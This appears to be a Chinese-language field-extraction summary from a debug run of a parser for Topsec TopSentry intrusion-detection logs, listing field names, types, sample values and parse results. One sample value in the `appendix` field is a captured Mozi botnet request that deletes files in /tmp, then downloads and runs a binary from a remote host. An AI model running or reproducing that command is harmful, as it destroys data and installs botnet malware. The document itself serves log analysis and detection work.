# WPL 解析字段汇总：`topas_topsentry`

> 本表由本地 debug parse 逐条生成；它是 I–N 字段证据归档，不替代 `org-desc.md` 或 SDM2 Schema。

- WPL：`models/wpl/topas_topsentry/parse.wpl`
- 样本：`data/in_dat/topas_topsentry/gen.dat`
- 样本 SHA-256：`6ed1c9356e20c781265a5a4461913f0a58088cd5d0800ee4a1a0731b2c9f6709`（用于保证重复生成结果可复核）
- 输入：4 条；逐条解析成功：3；失败：1；未运行：0

## 字段汇总

| 源字段 | 运行时类型 | 出现样本行 | 代表值（最多 3 个） | OML 是否读取 |
| --- | --- | ---: | --- | --- |
| `app` | `chars` | 2, 3, 4 | HTTP；Others；HTTP 上传 | 是 |
| `app_pro` | `chars` | 2, 3, 4 | 1；0 | 是 |
| `appendix` | `chars` | 2, 3, 4 | http://35.239.54.145:80/shell?cd+/tmp;rm+-rf+*;wget+http://192.168.1.1:8088/Mozi.a;chmod+777+Mozi.a;/tmp/Mozi.a+jaws；；http://172.7.77.106/ | 是 |
| `att_group` | `chars` | 2, 3, 4 |  | 是 |
| `client` | `chars` | 2, 3, 4 | ---,Hello, world；；---,curl/7.74.0 | 是 |
| `confidence` | `chars` | 2, 3, 4 | 1；0 | 是 |
| `cve` | `chars` | 2, 3, 4 |  | 是 |
| `ddev` | `chars` | 2, 3, 4 |  | 是 |
| `dev_id` | `chars` | 2, 3, 4 | 123456 | 是 |
| `dev_ip` | `chars` | 2, 3, 4 | 11.0.27.5 | 是 |
| `dev_name` | `chars` | 2, 3, 4 | TopsecOS | 是 |
| `dev_type` | `chars` | 2, 3, 4 | 1 | 是 |
| `dgeo` | `chars` | 2, 3, 4 | 美国；Private IP | 是 |
| `dip` | `chars` | 2, 3, 4 | 11.0.27.5 | 是 |
| `dipv6` | `chars` | 2, 3, 4 |  | 是 |
| `direction` | `chars` | 2, 3, 4 | s2c；；c2s | 是 |
| `dmac` | `chars` | 2, 3, 4 | 48:2C:D0:49:8F:D9；00:0C:29:71:62:F3；00:0C:29:FD:AA:CB | 是 |
| `domain` | `chars` | 2, 3, 4 | vulnerable.site.comtools；35.239.54.145:80； | 是 |
| `dport` | `digit` | 2, 3, 4 | 80 | 是 |
| `extension1` | `chars` | 2, 3, 4 | ；RQAANOpKQABABnEsrBBDZKwQQ8g= | 是 |
| `extension2` | `chars` | 2, 3, 4 |  | 是 |
| `extension3` | `chars` | 2, 3, 4 |  | 是 |
| `extension4` | `chars` | 2, 3, 4 |  | 是 |
| `extension5` | `chars` | 2, 3, 4 |  | 是 |
| `extension6` | `chars` | 2, 3, 4 |  | 是 |
| `extension7` | `chars` | 2, 3, 4 |  | 是 |
| `extension8` | `chars` | 2, 3, 4 |  | 是 |
| `file` | `chars` | 2, 3, 4 |  | 是 |
| `fingerprint` | `chars` | 2, 3, 4 | payload,474554#http_uri,77676574#http_uri,4D6F7A69#payload,557365722D4167656E743A2048656C6C6F2C20776F726C64#；；payload,617370# | 是 |
| `index` | `chars` | 2, 3, 4 | 301 | 是 |
| `ioc` | `chars` | 2, 3, 4 |  | 是 |
| `ioc_type` | `chars` | 2, 3, 4 |  | 是 |
| `kill_chain` | `chars` | 2, 3, 4 | 4；6；0 | 是 |
| `level` | `chars` | 2, 3, 4 | 2；1 | 是 |
| `malware_family` | `chars` | 2, 3, 4 |  | 是 |
| `method` | `chars` | 2, 3, 4 | GET；；POST | 是 |
| `msg` | `chars` | 2, 3, 4 | 发现 Mozi 僵尸网络传播；动态会话黑名单 [暴力破解, 目的IP:11.0.27.5]；发现上传非法类型文件(文件扩展名:asp) | 是 |
| `op` | `chars` | 2, 3, 4 | 1；2 | 是 |
| `policy` | `chars` | 2, 3, 4 |  | 是 |
| `proto` | `chars` | 2, 3, 4 | 2 | 是 |
| `recorder` | `chars` | 2, 3, 4 | tvdevent；ipsipbw；ipsintranetdefence | 是 |
| `repeat` | `digit` | 2, 3, 4 | 1 | 是 |
| `req_body` | `chars` | 2, 3, 4 | ；<base64> | 是 |
| `req_header` | `chars` | 2, 3, 4 | <base64>； | 是 |
| `resp_body` | `chars` | 2, 3, 4 |  | 是 |
| `resp_header` | `chars` | 2, 3, 4 | <base64>； | 是 |
| `response_code` | `chars` | 2, 3, 4 | 301 Moved Permanently；；200 OK | 是 |
| `result` | `chars` | 2, 3, 4 | 2；1 | 是 |
| `rule` | `chars` | 2, 3, 4 | 104173；；885298 | 是 |
| `sdev` | `chars` | 2, 3, 4 | feth0 | 是 |
| `server` | `chars` | 2, 3, 4 | ---,Apache/2.4.29 (Ubuntu)；；---,Apache/2.2.22 (Ubuntu) | 是 |
| `sgeo` | `chars` | 2, 3, 4 | 中国 北京市 海淀区；Private IP；美国 | 是 |
| `sid` | `chars` | 2, 3, 4 | 6641af3c00000e4；664eae16000006a；6641c564000209b | 是 |
| `sip` | `chars` | 2, 3, 4 | 11.0.27.5 | 是 |
| `sipv6` | `chars` | 2, 3, 4 |  | 是 |
| `smac` | `chars` | 2, 3, 4 | E0:00:84:94:15:2A；00:0C:29:F1:4A:1D；00:0C:29:04:2D:FC | 是 |
| `sport` | `digit` | 2, 3, 4 | 52103；32858；39840 | 是 |
| `sub_type` | `chars` | 2, 3, 4 | 1899；2499；1303 | 是 |
| `time` | `time` | 2, 3, 4 | 2026-09-02T14:12:12；2026-09-02T10:46:46；2026-09-02T15:46:44 | 是 |
| `type` | `chars` | 2, 3, 4 | 18；24；13 | 是 |
| `vendor` | `chars` | 2, 3, 4 | topsec | 是 |
| `vid` | `chars` | 2, 3, 4 |  | 是 |
| `x_forwarded_for` | `chars` | 2, 3, 4 |  | 是 |
| `x_real_ip` | `chars` | 2, 3, 4 |  | 是 |

## WPL rule 字段声明

| rule | 捕获字段 |
| --- | --- |
| `topas_topsentry_security_threat` | `app`, `app_pro`, `appendix`, `att_group`, `client`, `confidence`, `cve`, `ddev`, `dev_id`, `dev_ip`, `dev_name`, `dev_type`, `dgeo`, `dip`, `dipv6`, `direction`, `dmac`, `domain`, `dport`, `extension1`, `extension2`, `extension3`, `extension4`, `extension5`, `extension6`, `extension7`, `extension8`, `file`, `file_hash_alg`, `file_name`, `filesize`, `filetype`, `fingerprint`, `index`, `ioc`, `ioc_type`, `kill_chain`, `level`, `malware_family`, `md5`, `method`, `msg`, `op`, `policy`, `proto`, `recorder`, `repeat`, `req_body`, `req_header`, `resp_body`, `resp_header`, `response_code`, `result`, `rule`, `sdev`, `server`, `sgeo`, `sha1`, `sha256`, `sid`, `sip`, `sipv6`, `smac`, `sport`, `sub_type`, `time`, `type`, `vendor`, `vid`, `x_forwarded_for`, `x_real_ip` |

## 逐条解析状态

| 样本行 | 状态 | 字段数 | 错误 |
| ---: | --- | ---: | --- |
| 1 | `FAIL` | 0 | http://127.0.0.1:8081/api/debug/parse: HTTP 400: {"success":false,"error":{"code":"biz.wpl_parse_error","message":"WPL 解析失败\n  -> Info: 解析深度: 1\n规则 1 最深匹配字符序号 2。日志上下文:\nvendor=\"topsec\" dev_ty…\n ↑ This is the final ma… |
| 2 | `OK` | 64 |  |
| 3 | `OK` | 64 |  |
| 4 | `OK` | 64 |  |
